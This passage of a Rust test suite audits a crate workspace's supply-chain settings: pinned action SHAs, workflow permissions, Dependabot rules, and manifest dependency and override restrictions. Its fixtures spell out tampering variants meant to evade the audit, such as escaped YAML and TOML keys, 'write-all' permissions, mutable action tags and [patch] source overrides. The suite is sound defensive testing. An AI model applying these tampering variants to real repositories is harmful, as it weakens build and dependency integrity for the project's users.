                errs.push(format!(
                    "crates/{cname}/Cargo.toml missing `rust-version = \"1.100\"` in [package]"
                ));
            }
            if dir.join("src/lib.rs").is_file() && !doc_has_header(&doc, &["lib"]) {
                errs.push(format!(
                    "crates/{cname}/Cargo.toml missing explicit `[lib]` for src/lib.rs"
                ));
            }
            if dir.join("src/main.rs").is_file() && !doc_has_header(&doc, &["bin"]) {
                errs.push(format!(
                    "crates/{cname}/Cargo.toml missing explicit `[[bin]]` for src/main.rs"
                ));
            }

            // 인용 세그먼트까지 정규화된 테이블 헤더(`[dependencies.serde]`, `["dependencies"."rayon"]`, `[target....]`) 차단
            let mut disallowed_dep_tables: BTreeSet<Vec<String>> = BTreeSet::new();
            for hdr in &doc.headers {
                let is_target = hdr.path.first().map(String::as_str) == Some("target");
                let is_nested_dep = hdr.path.len() > 1
                    && hdr
                        .path
                        .iter()
                        .any(|seg| DEP_TABLES.contains(&seg.as_str()));
                if is_target || is_nested_dep {
                    disallowed_dep_tables.insert(hdr.path.clone());
                    errs.push(format!(
                        "crates/{cname}/Cargo.toml disallowed dependency table `[{}]` (normalized `{}` at line {})",
                        hdr.raw_name,
                        hdr.path.join("."),
                        hdr.line
                    ));
                }
            }

            // 모든 펼쳐진 키 경로 기준으로 의존성 항목 검증(`xworkspace = true`, `serde = "1.0"`, 최상위 `dependencies.foo = "1"` 등 전수 차단)
            let mut dep_groups: BTreeMap<(String, String), Vec<&FlatTomlEntry>> = BTreeMap::new();
            for entry in &doc.entries {
                if override_headers
                    .iter()
                    .any(|bad| entry.full_path.starts_with(bad))
                    || disallowed_dep_tables
                        .iter()
                        .any(|bad| entry.full_path.starts_with(bad))
                {
                    continue;
                }
                let starts_target = entry.full_path.first().map(String::as_str) == Some("target");
                let starts_dep = entry
                    .full_path
                    .first()
                    .is_some_and(|s| DEP_TABLES.contains(&s.as_str()));
                let contains_dep_elsewhere = !starts_dep
                    && entry
                        .full_path
                        .iter()
                        .any(|s| DEP_TABLES.contains(&s.as_str()));
                if starts_target || contains_dep_elsewhere {
                    errs.push(format!(
                        "crates/{cname}/Cargo.toml disallowed dependency table/key `{}` (`{} = {}` at line {})",
                        entry.full_path.join("."),
                        entry.raw_key,
                        entry.value,
                        entry.line
                    ));
                    continue;
                }
                if starts_dep {
                    if entry.full_path.len() != 3 {
                        errs.push(format!(
                            "crates/{cname}/Cargo.toml non-workspace dependency `{} = {}` in [{}] (line {})",
                            entry.raw_key, entry.value, entry.full_path[0], entry.line
                        ));
                    } else {
                        dep_groups
                            .entry((entry.full_path[0].clone(), entry.full_path[1].clone()))
                            .or_default()
                            .push(entry);
                    }
                }
            }

            for ((dep_table, dep_name), group_entries) in dep_groups {
                let mut saw_ws_true = false;
                let mut invalid_subkey = false;
                for ge in &group_entries {
                    let subkey = ge.full_path[2].as_str();
                    if !ALLOWED_WS_DEP_SUBKEYS.contains(&subkey) {
                        invalid_subkey = true;
                        errs.push(format!(
                            "crates/{cname}/Cargo.toml non-workspace dependency `{dep_name}` has disallowed key `{subkey} = {}` in [{dep_table}] (line {})",
                            ge.value, ge.line
                        ));
                    } else if subkey == "workspace" {
                        if ge.value == "true" {
                            saw_ws_true = true;
                        } else {
                            invalid_subkey = true;
                            errs.push(format!(
                                "crates/{cname}/Cargo.toml non-workspace dependency `{dep_name}` must set boolean `workspace = true` (got `{}` at line {})",
                                ge.value, ge.line
                            ));
                        }
                    }
                }
                if !saw_ws_true && !invalid_subkey {
                    let line = group_entries.first().map_or(0, |e| e.line);
                    errs.push(format!(
                        "crates/{cname}/Cargo.toml non-workspace dependency `{dep_name}` missing `workspace = true` in [{dep_table}] (line {line})"
                    ));
                }
            }
        }
    }
    for exp in expected_members {
        if !seen_members.contains(exp) {
            errs.push(format!("missing expected member crate `{exp}`"));
        }
    }

    errs
}

fn copy_fixture(src_root: &Path, dst_root: &Path) {
    for rel in [
        "Cargo.toml",
        "Cargo.lock",
        "rust-toolchain.toml",
        ".github/dependabot.yml",
        ".github/workflows/ci.yml",
        ".github/workflows/deploy.yml",
    ] {
        let s = src_root.join(rel);
        let d = dst_root.join(rel);
        fs::create_dir_all(d.parent().unwrap()).unwrap();
        fs::copy(s, d).unwrap();
    }
    for c in [
        "klaw-bench",
        "klaw-db",
        "klaw-db-load",
        "klaw-query",
        "klaw-serve",
        "klaw-store",
    ] {
        let sdir = src_root.join("crates").join(c);
        let ddir = dst_root.join("crates").join(c);
        fs::create_dir_all(ddir.join("src")).unwrap();
        fs::copy(sdir.join("Cargo.toml"), ddir.join("Cargo.toml")).unwrap();
        if sdir.join("src/lib.rs").is_file() {
            fs::write(ddir.join("src/lib.rs"), "").unwrap();
        }
        if sdir.join("src/main.rs").is_file() {
            fs::write(ddir.join("src/main.rs"), "fn main() {}\n").unwrap();
        }
    }
}

#[test]
fn inv10_supply_chain_pinning_positive_and_negative_controls() {
    let real_root = workspace_root();

    // NEG: 실제 저장소 루트는 공급망 고정 검사를 오류 0건으로 통과해야 함
    let errs = audit_supply_chain(&real_root);
    assert!(
        errs.is_empty(),
        "workspace root failed supply-chain audit: {errs:#?}"
    );

    let tmp_base = std::env::temp_dir().join(format!("klaw_store_sc_inv10_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp_base);

    // POS 1: 워크플로에 가변 태그(`@v4`), 인용/공백 `uses :`, flow/anchor `uses`가 유입되면 거부해야 함.
    let p1 = tmp_base.join("pos_mutable_tag");
    copy_fixture(&real_root, &p1);
    let deploy_original =
        fs::read_to_string(real_root.join(".github/workflows/deploy.yml")).unwrap();
    for bump in [None, Some("0123456789abcdef0123456789abcdef01234567")] {
        let deploy = match bump {
            Some(sha) => retag_action(&deploy_original, "actions/upload-artifact", sha)
                .expect("deploy.yml must contain the upload-artifact uses step"),
            None => deploy_original.clone(),
        };
        fs::write(p1.join(".github/workflows/deploy.yml"), &deploy).unwrap();
        let clean = audit_supply_chain(&p1);
        assert!(
            clean.is_empty(),
            "pinned workflow fixture must pass audit before mutation: {clean:#?}"
        );
        let mutated = retag_action(&deploy, "actions/upload-artifact", "v4")
            .expect("upload-artifact uses step must be retaggable");
        assert_ne!(mutated, deploy, "derived mutation must not be a no-op");
        assert!(
            mutated.contains("actions/upload-artifact@v4"),
            "mutation must rewrite the actual SHA suffix to @v4"
        );
        fs::write(p1.join(".github/workflows/deploy.yml"), &mutated).unwrap();
        assert!(
            audit_supply_chain(&p1)
                .iter()
                .any(|e| e.contains("unpinned action")),
            "mutable action tag must be rejected"
        );
    }
    for uses_variant in [
        "      - \"uses\": actions/checkout@v4\n",
        "      - \"\\u0075ses\": actions/checkout@v4\n",
        "      - \"\\x75ses\": actions/checkout@v4\n",
        "      - uses : actions/checkout@v4\n",
        "      - {uses: actions/checkout@v4}\n",
        "      - &s {uses: actions/checkout@v4}\n",
    ] {
        fs::write(
            p1.join(".github/workflows/deploy.yml"),
            format!("{deploy_original}\n{uses_variant}"),
        )
        .unwrap();
        let eu = audit_supply_chain(&p1);
        assert!(
            eu.iter().any(|e| e.contains("unpinned action")),
            "unpinned uses variant `{uses_variant}` must be rejected: {eu:#?}"
        );
    }
    // 양성 대조: 이스케이프로 표기한 유효 고정 `uses` 는 정규화되어 통과해야 함
    let checkout_sha = deploy_original
        .split("actions/checkout@")
        .nth(1)
        .and_then(|s| s.get(..40))
        .expect("deploy.yml must pin actions/checkout with 40-char SHA");
    for pinned_escaped_uses in [
        format!("      - \"\\u0075ses\": actions/checkout@{checkout_sha}\n"),
        format!("      - \"\\x75ses\": actions/checkout@{checkout_sha}\n"),
    ] {
        fs::write(
            p1.join(".github/workflows/deploy.yml"),
            format!("{deploy_original}\n{pinned_escaped_uses}"),
        )
        .unwrap();
        let ep = audit_supply_chain(&p1);
        assert!(
            ep.is_empty(),
            "pinned escaped uses variant `{pinned_escaped_uses}` must pass audit: {ep:#?}"
        );
    }
    fs::write(p1.join(".github/workflows/deploy.yml"), &deploy_original).unwrap();

    // POS 2: 최소 권한 `permissions: contents: read` 누락 시 거부해야 함
    let p2 = tmp_base.join("pos_missing_perm");
    copy_fixture(&real_root, &p2);
    let ci = fs::read_to_string(p2.join(".github/workflows/ci.yml")).unwrap();
    let ci_no_perm = ci.replacen("permissions:\n  contents: read\n", "", 1);
    assert_ne!(ci_no_perm, ci, "ci.yml permissions block anchor must exist");
    fs::write(p2.join(".github/workflows/ci.yml"), ci_no_perm).unwrap();
    assert!(
        audit_supply_chain(&p2)
            .iter()
            .any(|e| e.contains("permissions")),
        "missing permissions block must be rejected"
    );

    // POS 3: dependabot.yml target-branch 변조 또는 필수 생태계·그룹·패턴 주석 처리 시 거부해야 함
    let p3 = tmp_base.join("pos_bad_dependabot");
    copy_fixture(&real_root, &p3);
    let dep = fs::read_to_string(p3.join(".github/dependabot.yml")).unwrap();
    let dep_main = dep.replacen("target-branch: \"develop\"", "target-branch: \"main\"", 1);
    assert_ne!(dep_main, dep);
    fs::write(p3.join(".github/dependabot.yml"), dep_main).unwrap();
    assert!(
        audit_supply_chain(&p3)
            .iter()
            .any(|e| e.contains("dependabot.yml")),
        "non-develop dependabot target-branch must be rejected"
    );
    for (target_line, commented_line) in [
        (
            "  - package-ecosystem: \"cargo\"",
            "  # - package-ecosystem: \"cargo\"",
        ),
        (
            "  - package-ecosystem: \"github-actions\"",
            "  # - package-ecosystem: \"github-actions\"",
        ),
        ("      rustcrypto-digest:", "      # rustcrypto-digest:"),
        ("          - \"sha2\"", "          # - \"sha2\""),
        ("          - \"md-5\"", "          # - \"md-5\""),
        ("version: 2", "# version: 2"),
    ] {
        let mutated = dep.replacen(target_line, commented_line, 1);
        assert_ne!(
            mutated, dep,
            "dependabot.yml anchor `{target_line}` must exist"
        );
        fs::write(p3.join(".github/dependabot.yml"), &mutated).unwrap();
        let ed = audit_supply_chain(&p3);
        assert!(
            ed.iter().any(|e| e.contains("dependabot.yml")),
            "commented-out dependabot line `{target_line}` must fail audit: {ed:#?}"
        );
    }
    // 허용 범위(1..=5) 내 다른 limit 값도 정상 통과해야 함(음성 대조). 현재 값이 3이면 2로,
    // 아니면 3으로 바꿔 그룹핑으로 limit 이 이미 3인 dependabot.yml 에서도 변이가 no-op 이 되지 않게 한다.
    let (limit_from, limit_to) = if dep.contains("open-pull-requests-limit: 3") {
        ("open-pull-requests-limit: 3", "open-pull-requests-limit: 2")
    } else {
        ("open-pull-requests-limit: 5", "open-pull-requests-limit: 3")
    };
    let dep_limit_3 = dep.replace(limit_from, limit_to);
    assert_ne!(dep_limit_3, dep);
    fs::write(p3.join(".github/dependabot.yml"), &dep_limit_3).unwrap();
    let e_limit_ok = audit_supply_chain(&p3);
    assert!(
        e_limit_ok.is_empty(),
        "allowed open-pull-requests-limit within 1..=5 must pass audit: {e_limit_ok:#?}"
    );

    // POS 3b (klaw-spec#45): extended allowlist keys (schedule day/time/timezone,
    // groups update-types minor/patch, ignore dependency-name klaw-*/ksem-*)
    // pass; every disallowed variant fails closed.
    let extended_dep: &str = concat!(
        "version: 2\n",
        "updates:\n",
        "  - package-ecosystem: \"cargo\"\n",
        "    directory: \"/\"\n",
        "    target-branch: \"develop\"\n",
        "    schedule:\n",
        "      interval: \"weekly\"\n",
        "      day: \"tuesday\"\n",
        "      time: \"09:00\"\n",
        "      timezone: \"Asia/Seoul\"\n",
        "    open-pull-requests-limit: 3\n",
        "    commit-message:\n",
        "      prefix: \"chore(deps)\"\n",
        "    groups:\n",
        "      rustcrypto-digest:\n",
        "        patterns:\n",
        "          - \"sha2\"\n",
        "          - \"md-5\"\n",
        "      minor-and-patch:\n",
        "        patterns:\n",
        "          - \"*\"\n",
        "        update-types:\n",
        "          - \"minor\"\n",
        "          - \"patch\"\n",
        "    ignore:\n",
        "      - dependency-name: \"klaw-*\"\n",
        "      - dependency-name: \"ksem-*\"\n",
        "  - package-ecosystem: \"github-actions\"\n",
        "    directory: \"/\"\n",
        "    target-branch: \"develop\"\n",
        "    schedule:\n",
        "      interval: \"weekly\"\n",
        "      day: \"tuesday\"\n",
        "      time: \"09:00\"\n",
        "      timezone: \"Asia/Seoul\"\n",
        "    open-pull-requests-limit: 3\n",
        "    commit-message:\n",
        "      prefix: \"ci(deps)\"\n",
        "    groups:\n",
        "      minor-and-patch:\n",
        "        patterns:\n",
        "          - \"*\"\n",
        "        update-types:\n",
        "          - \"minor\"\n",
        "          - \"patch\"\n"
    );
    let mut ext_errs = Vec::new();
    audit_dependabot(extended_dep, &mut ext_errs);
    assert!(
        ext_errs.is_empty(),
        "extended allowlist dependabot must pass audit: {ext_errs:#?}"
    );
    let ignore_block = "    ignore:\n      - dependency-name: \"klaw-*\"\n      - dependency-name: \"ksem-*\"\n";
    let allowlist_bad: Vec<(&str, String, &str)> = vec![
        (
            "update-types major",
            extended_dep.replacen("- \"minor\"", "- \"major\"", 1),
            "update-types",
        ),
        (
            "timezone UTC",
            extended_dep.replacen("timezone: \"Asia/Seoul\"", "timezone: \"UTC\"", 1),
            "schedule.timezone",
        ),
        (
            "time not two digit",
            extended_dep.replacen("time: \"09:00\"", "time: \"9:00\"", 1),
            "schedule.time",
        ),
        (
            "day uppercase",
            extended_dep.replacen("day: \"tuesday\"", "day: \"Tuesday\"", 1),
            "schedule.day",
        ),
        (
            "ignore bad dependency",
            extended_dep.replacen(
                "dependency-name: \"klaw-*\"",
                "dependency-name: \"other-*\"",
                1,
            ),
            "ignore.dependency-name",
        ),
        (
            "ignore extra key",
            extended_dep.replacen(
                "      - dependency-name: \"klaw-*\"\n",
                "      - dependency-name: \"klaw-*\"\n        versions: \">=1\"\n",
                1,
            ),
            "additional keys forbidden",
        ),
        (
            "ignore scalar",
            extended_dep.replacen(ignore_block, "    ignore: \"klaw-*\"\n", 1),
            "ignore",
        ),
        (
            "unknown schedule key",
            extended_dep.replacen(
                "      timezone: \"Asia/Seoul\"\n",
                "      timezone: \"Asia/Seoul\"\n      cron: \"* * * * *\"\n",
                1,
            ),
            "unexpected schedule entry",
        ),
        (
            "unknown group key",
            extended_dep.replacen(
                "      minor-and-patch:\n",
                "      minor-and-patch:\n        exclude-patterns:\n          - \"foo\"\n",
                1,
            ),
            "unexpected group entry",
        ),
        (
            "flow update-types",
            extended_dep.replacen(
                "        update-types:\n          - \"minor\"\n          - \"patch\"\n",
                "        update-types: [\"minor\", \"patch\"]\n",
                1,
            ),
            "flow/anchor/multi-doc",
        ),
        (
            "duplicate group patterns key",
            extended_dep.replacen(
                "      rustcrypto-digest:\n        patterns:\n          - \"sha2\"\n          - \"md-5\"\n",
                "      rustcrypto-digest:\n        patterns:\n          - \"sha2\"\n          - \"md-5\"\n        patterns:\n          - \"sha2\"\n          - \"md-5\"\n",
                1,
            ),
            "duplicate group key `patterns`",
        ),
        (
            "duplicate group update-types key",
            extended_dep.replacen(
                "        update-types:\n          - \"minor\"\n          - \"patch\"\n",
                "        update-types:\n          - \"minor\"\n          - \"patch\"\n        update-types:\n          - \"minor\"\n          - \"patch\"\n",
                1,
            ),
            "duplicate group key `update-types`",
        ),
        (
            "duplicate update-types item",
            extended_dep.replacen(
                "        update-types:\n          - \"minor\"\n          - \"patch\"\n",
                "        update-types:\n          - \"minor\"\n          - \"minor\"\n",
                1,
            ),
            "`groups.<name>.update-types` value `minor` is duplicated",
        ),
        (
            "duplicate ignore.dependency-name item",
            extended_dep.replacen(
                "      - dependency-name: \"ksem-*\"\n",
                "      - dependency-name: \"klaw-*\"\n",
                1,
            ),
            "duplicate `ignore.dependency-name` value `klaw-*`",
        ),
        (
            "duplicate entry-level ignore block",
            extended_dep.replacen(
                ignore_block,
                "    ignore:\n      - dependency-name: \"klaw-*\"\n      - dependency-name: \"ksem-*\"\n    ignore:\n      - dependency-name: \"klaw-*\"\n",
                1,
            ),
            "duplicate update key `ignore`",
        ),
        (
            "empty patterns block",
            extended_dep.replacen(
                "      minor-and-patch:\n        patterns:\n          - \"*\"\n        update-types:\n          - \"minor\"\n          - \"patch\"\n",
                "      minor-and-patch:\n        patterns:\n        update-types:\n          - \"minor\"\n          - \"patch\"\n",
                1,
            ),
            "missing a non-empty `patterns`",
        ),
        (
            "empty update-types block",
            extended_dep.replacen(
                "        update-types:\n          - \"minor\"\n          - \"patch\"\n",
                "        update-types:\n",
                1,
            ),
            "has an empty `update-types:` block",
        ),
        (
            "empty ignore block",
            extended_dep.replacen(ignore_block, "    ignore:\n", 1),
            "`ignore:` block is empty",
        ),
        (
            "inline anchor timezone",
            extended_dep.replacen(
                "timezone: \"Asia/Seoul\"",
                "timezone: &tz \"Asia/Seoul\"",
                1,
            ),
            "flow/anchor/multi-doc",
        ),
        (
            "alias patterns item",
            extended_dep.replacen(
                "      minor-and-patch:\n        patterns:\n          - \"*\"\n",
                "      minor-and-patch:\n        patterns:\n          - *foo\n",
                1,
            ),
            "flow/anchor/multi-doc",
        ),
    ];
    for (label, mutated, needle) in allowlist_bad {
        assert_ne!(
            mutated.as_str(),
            extended_dep,
            "allowlist NEG `{label}` mutation must not be a no-op"
        );
        let mut e = Vec::new();
        audit_dependabot(&mutated, &mut e);
        assert!(
            e.iter().any(|x| x.contains(needle)),
            "allowlist NEG `{label}` expected `{needle}`, got {e:#?}"
        );
    }

    // POS 4: 멤버 크레이트 죽은 Cargo.lock, publish=false 누락, 비-workspace 의존성, release 산술 검사 약화 거부
    let p4 = tmp_base.join("pos_bad_manifest");
    copy_fixture(&real_root, &p4);
    fs::write(p4.join("crates/klaw-serve/Cargo.lock"), "# dead lock\n").unwrap();
    let serve_toml = fs::read_to_string(p4.join("crates/klaw-serve/Cargo.toml")).unwrap();
    fs::write(
        p4.join("crates/klaw-serve/Cargo.toml"),
        serve_toml.replacen("publish = false\n", "", 1).replacen(
            "serde.workspace = true",
            "serde = \"1.0\"",
            1,
        ),
    )
    .unwrap();
    let root_toml = fs::read_to_string(p4.join("Cargo.toml")).unwrap();
    fs::write(
        p4.join("Cargo.toml"),
        root_toml.replacen("overflow-checks = true", "overflow-checks = false", 1),
    )
    .unwrap();
    let e4 = audit_supply_chain(&p4);
    assert!(e4.iter().any(|e| e.contains("dead member lockfile")));
    assert!(e4.iter().any(|e| e.contains("publish = false")));
    assert!(e4.iter().any(|e| e.contains("non-workspace dependency")));
    assert!(e4.iter().any(|e| e.contains("overflow-checks")));

    // POS 5: 잡 단위 `permissions:` 재정의(일반·인용 키·콜론 앞 공백·단일 따옴표·플로 매핑 전 변형) 거부
    let p5 = tmp_base.join("pos_job_level_perm");
    copy_fixture(&real_root, &p5);
    let deploy = fs::read_to_string(p5.join(".github/workflows/deploy.yml")).unwrap();
    let job_perm_variants = [
        (
            "  deploy:\n    needs: build\n",
            "  deploy:\n    needs: build\n    permissions:\n      contents: write\n",
        ),
        (
            "  deploy:\n    needs: build\n",
            "  deploy:\n    needs: build\n    permissions: write-all\n",
        ),
        (
            "  deploy:\n    needs: build\n",
            "  deploy:\n    needs: build\n    \"permissions\": write-all\n",
        ),
        (
            "  deploy:\n    needs: build\n",
            "  deploy:\n    needs: build\n    'permissions': write-all\n",
        ),
        (
            "  deploy:\n    needs: build\n",
            "  deploy:\n    needs: build\n    permissions : write-all\n",
        ),
        (
            "  deploy:\n    needs: build\n",
            "  deploy:\n    needs: build\n    \"permissions\" : { contents: write }\n",
        ),
        (
            "  deploy:\n    needs: build\n",
            "  deploy:\n    needs: build\n    \"\\u0070ermissions\": write-all\n",
        ),
        (
            "  deploy:\n    needs: build\n",
            "  deploy:\n    needs: build\n    \"\\x70ermissions\": write-all\n",
        ),
    ];
    for (anchor, replacement) in job_perm_variants {
        let mutated = deploy.replacen(anchor, replacement, 1);
        assert_ne!(
            mutated, deploy,
            "deploy.yml anchor must exist for job-level permissions fixture"
        );
        fs::write(p5.join(".github/workflows/deploy.yml"), &mutated).unwrap();
        let e5 = audit_supply_chain(&p5);
        assert!(
            e5.iter()
                .any(|e| e.contains("deploy.yml") && e.contains("job-level permissions")),
            "job-level permissions override `{replacement}` must be rejected: {e5:#?}"
        );
    }
    fs::write(p5.join(".github/workflows/deploy.yml"), &deploy).unwrap();
    assert!(
        audit_supply_chain(&p5).is_empty(),
        "restored deploy.yml fixture must pass audit"
    );

    // POS 6: 매니페스트 변형 — 주석 플래그, 인용/비인용 세부·대상 의존성 표, xworkspace·문자열·혼합 비상속 의존성 거부
    let p6 = tmp_base.join("pos_manifest_variants");
    copy_fixture(&real_root, &p6);
    let serve_orig = fs::read_to_string(p6.join("crates/klaw-serve/Cargo.toml")).unwrap();
    let commented = serve_orig
        .replacen("publish = false\n", "# publish = false\n", 1)
        .replacen(
            "rust-version = \"1.100\"\n",
            "# rust-version = \"1.100\"\n",
            1,
        )
        .replacen("autobins = false\n", "# autobins = false\n", 1);
    assert_ne!(commented, serve_orig, "flag anchors must exist");
    fs::write(p6.join("crates/klaw-serve/Cargo.toml"), &commented).unwrap();
    let e6a = audit_supply_chain(&p6);
    assert!(
        e6a.iter().any(|e| e.contains("publish = false")),
        "commented-out publish flag must not satisfy audit: {e6a:#?}"
    );
    assert!(
        e6a.iter().any(|e| e.contains("rust-version = \"1.100\"")),
        "commented-out rust-version flag must not satisfy audit: {e6a:#?}"
    );
    assert!(
        e6a.iter().any(|e| e.contains("autobins = false")),
        "commented-out autobins flag must not satisfy audit: {e6a:#?}"
    );

    // 세부·대상 의존성 표(비인용, 쌍따옴표 세그먼트 `["dependencies"."rayon"]`, 홑따옴표·공백, 인용 target 표)
    for bad_table in [
        "[dependencies.serde]\nversion = \"1.0\"\n",
        "[\"dependencies\".\"rayon\"]\nversion = \"1\"\n",
        "[ 'dependencies' . rayon ]\nversion = \"1\"\n",
        "[target.'cfg(unix)'.dependencies]\nlibc = \"0.2\"\n",
        "[\"target\".\"cfg(unix)\".\"dependencies\"]\nlibc = \"0.2\"\n",
    ] {
        fs::write(
            p6.join("crates/klaw-serve/Cargo.toml"),
            format!("{serve_orig}\n{bad_table}"),
        )
        .unwrap();
        let et = audit_supply_chain(&p6);
        assert!(
            et.iter().any(|e| e.contains("disallowed dependency table")),
            "disallowed table `{bad_table}` must be rejected: {et:#?}"
        );
    }

    // 비상속 의존성 우회 변형(`xworkspace = true`, 문자열 `"workspace=true"`, `workspace = true` + `version`, 문자열 `"true"`, 인용 `["dependencies"]`, 최상위 점 키)
    let bad_dep_mutations = [
        format!("{serve_orig}\nrayon = {{ version = \"1\", xworkspace = true }}\n"),
        format!("{serve_orig}\nrayon = {{ version = \"1\", package = \"workspace=true\" }}\n"),
        format!("{serve_orig}\nrayon = {{ workspace = true, version = \"1\" }}\n"),
        serve_orig.replacen("serde.workspace = true", "serde.workspace = \"true\"", 1),
        serve_orig.replacen(
            "serde_json.workspace = true",
            "serde_json = {\n  version = \"1.0\"\n}",
            1,
        ),
        format!("{serve_orig}\n[\"dependencies\"]\nrayon = \"1.0\"\n"),
        format!("dependencies.rayon = \"1.0\"\n{serve_orig}"),
        serve_orig
            .replacen("[dependencies]", "[\"\\u0064ependencies\"]", 1)
            .replacen("serde.workspace = true", "serde = \"1.0\"", 1),
    ];
    for mutated_manifest in bad_dep_mutations {
        fs::write(p6.join("crates/klaw-serve/Cargo.toml"), &mutated_manifest).unwrap();
        let ed = audit_supply_chain(&p6);
        assert!(
            ed.iter()
                .any(|e| e.contains("non-workspace dependency")
                    || e.contains("disallowed dependency")),
            "non-workspace dependency mutation must be rejected:\n{mutated_manifest}\ngot: {ed:#?}"
        );
    }

    // 적법한 인용 TOML 키(`"publish" = false`, `"serde" = { "workspace" = true, features = ["derive"] }`)는 정상 통과해야 함(음성 대조)
    let valid_quoted = serve_orig
        .replacen("publish = false", "\"publish\" = false", 1)
        .replacen(
            "serde.workspace = true",
            "\"serde\" = { \"workspace\" = true, features = [\"derive\"] }",
            1,
        );
    assert_ne!(valid_quoted, serve_orig);
    fs::write(p6.join("crates/klaw-serve/Cargo.toml"), &valid_quoted).unwrap();
    let e_valid_quoted = audit_supply_chain(&p6);
    assert!(
        e_valid_quoted.is_empty(),
        "semantically valid quoted workspace inheritance must pass audit: {e_valid_quoted:#?}"
    );

    // 양성 대조: 유니코드 이스케이프로 표기한 유효 인용 키(`\u0070ublish`, `\u0064ependencies`, `\u0077orkspace`)도 통과
    let valid_escaped_quoted = serve_orig
        .replacen("publish = false", "\"\\u0070ublish\" = false", 1)
        .replacen("[dependencies]", "[\"\\u0064ependencies\"]", 1)
        .replacen(
            "serde.workspace = true",
            "\"\\u0073erde\" = { \"\\u0077orkspace\" = true, features = [\"derive\"] }",
            1,
        );
    assert_ne!(valid_escaped_quoted, serve_orig);
    fs::write(
        p6.join("crates/klaw-serve/Cargo.toml"),
        &valid_escaped_quoted,
    )
    .unwrap();
    let e_valid_escaped = audit_supply_chain(&p6);
    assert!(
        e_valid_escaped.is_empty(),
        "semantically valid unicode-escaped quoted workspace keys must pass audit: {e_valid_escaped:#?}"
    );

    // 원복 시 통과(음성 대조)
    fs::write(p6.join("crates/klaw-serve/Cargo.toml"), &serve_orig).unwrap();
    assert!(
        audit_supply_chain(&p6).is_empty(),
        "restored manifest fixture must pass audit"
    );

    // POS 7: 루트·멤버 매니페스트의 `[patch]`/`[replace]` 소스 오버라이드(인용·이스케이프 세그먼트, 점 키 포함) 거부
    let p7 = tmp_base.join("pos_manifest_override");
    copy_fixture(&real_root, &p7);
    let root_orig = fs::read_to_string(p7.join("Cargo.toml")).unwrap();
    for mutated_root in [
        format!("{root_orig}\n[patch.crates-io]\nserde = {{ path = \"crates/klaw-serve\" }}\n"),
        format!("{root_orig}\n[\"\\u0070atch\".crates-io]\nserde = {{ path = \"crates/klaw-serve\" }}\n"),
        format!("{root_orig}\n['patch'.crates-io]\nserde = {{ path = \"crates/klaw-serve\" }}\n"),
        format!("{root_orig}\n[replace]\n\"serde:1.0.0\" = {{ path = \"crates/klaw-serve\" }}\n"),
        format!("patch.crates-io.serde = {{ path = \"crates/klaw-serve\" }}\n{root_orig}"),
        format!("patch = {{ crates-io = {{ serde = {{ path = \"crates/klaw-serve\" }} }} }}\n{root_orig}"),
    ] {
        fs::write(p7.join("Cargo.toml"), &mutated_root).unwrap();
        let eo = audit_supply_chain(&p7);
        assert!(
            eo.iter()
                .any(|e| e.contains("root Cargo.toml") && e.contains("source override")),
            "root manifest override mutation must be rejected:\n{mutated_root}\ngot: {eo:#?}"
        );
    }
    fs::write(p7.join("Cargo.toml"), &root_orig).unwrap();
    assert!(
        audit_supply_chain(&p7).is_empty(),
        "restored root manifest fixture must pass audit"
    );

    let serve_for_override = fs::read_to_string(p7.join("crates/klaw-serve/Cargo.toml")).unwrap();
    for member_override in [
        format!("{serve_for_override}\n[patch.crates-io]\nserde = {{ path = \"../klaw-store\" }}\n"),
        format!("{serve_for_override}\n[\"replace\"]\n\"serde:1.0.0\" = {{ path = \"../klaw-store\" }}\n"),
        format!("patch.crates-io.serde = {{ path = \"../klaw-store\" }}\n{serve_for_override}"),
    ] {
        fs::write(p7.join("crates/klaw-serve/Cargo.toml"), &member_override).unwrap();
        let em = audit_supply_chain(&p7);
        assert!(
            em.iter().any(|e| e.contains("crates/klaw-serve/Cargo.toml")
                && e.contains("source override")),
            "member manifest override mutation must be rejected:\n{member_override}\ngot: {em:#?}"
        );
    }
    fs::write(p7.join("crates/klaw-serve/Cargo.toml"), &serve_for_override).unwrap();
    assert!(
        audit_supply_chain(&p7).is_empty(),
        "restored member manifest fixture must pass audit"
    );

    let _ = fs::remove_dir_all(&tmp_base);
}

#[test]
fn inv10_ci_gov_cache_key_matches_rev_prefix_controls() {
    let real_root = workspace_root();
    let baseline_errs = audit_supply_chain(&real_root);
    assert!(
        baseline_errs.is_empty(),
        "workspace root failed supply-chain audit: {baseline_errs:#?}"
    );

    let tmp_base =
        std::env::temp_dir().join(format!("klaw_store_sc_inv10_cache_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp_base);
    let p = tmp_base.join("cache_key_controls");
    copy_fixture(&real_root, &p);

    let ci_original = fs::read_to_string(real_root.join(".github/workflows/ci.yml")).unwrap();
    let rev = "279ada60fc04653824f82a2191eab00d3f2f5e2d";
    let key_line = "          key: klaw-gov-279ada60fc04";
    let key_value = "klaw-gov-279ada60fc04";
    let expected_key = format!("klaw-gov-{}", &rev[..12]);
    assert_eq!(expected_key, key_value);
    assert_eq!(
        ci_original.matches(rev).count(),
        1,
        "ci.yml must carry exactly one klaw-gov --rev pin"
    );
    assert_eq!(
        ci_original.matches(key_value).count(),
        1,
        "ci.yml must carry exactly one klaw-gov cache key"
    );

    // POS-1: 기준선 fixture 통과.
    let clean = audit_supply_chain(&p);
    assert!(
        clean.is_empty(),
        "baseline fixture must pass audit: {clean:#?}"
    );

    // POS-2: 따옴표 스칼라와 flow mapping 도 같은 캐시 key 값으로 정규화되어 통과해야 함.
    for (label, mutated) in [
        (
            "double-quoted-value",
            ci_original.replacen(key_value, "\"klaw-gov-279ada60fc04\"", 1),
        ),
        (
            "single-quoted-value",
            ci_original.replacen(key_value, "'klaw-gov-279ada60fc04'", 1),
        ),
        (
            "flow-with-mapping",
            ci_original.replacen(
                "        with:\n          key: klaw-gov-279ada60fc04",
                "        with: { key: klaw-gov-279ada60fc04 }",
                1,
            ),
        ),
    ] {
        assert_ne!(mutated, ci_original, "POS `{label}` mutation did not apply");
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let e = audit_supply_chain(&p);
        assert!(e.is_empty(), "POS `{label}` must pass audit: {e:#?}");
    }

    // POS-3: `--rev` 핀과 12자 key prefix 를 함께 옮겨도 통과해야 함(리터럴 하드코딩 아님을 고정).
    let moved_rev = "0123456789abcdef0123456789abcdef01234567";
    let moved_pair =
        ci_original
            .replacen(rev, moved_rev, 1)
            .replacen(key_value, "klaw-gov-0123456789ab", 1);
    assert_ne!(moved_pair, ci_original);
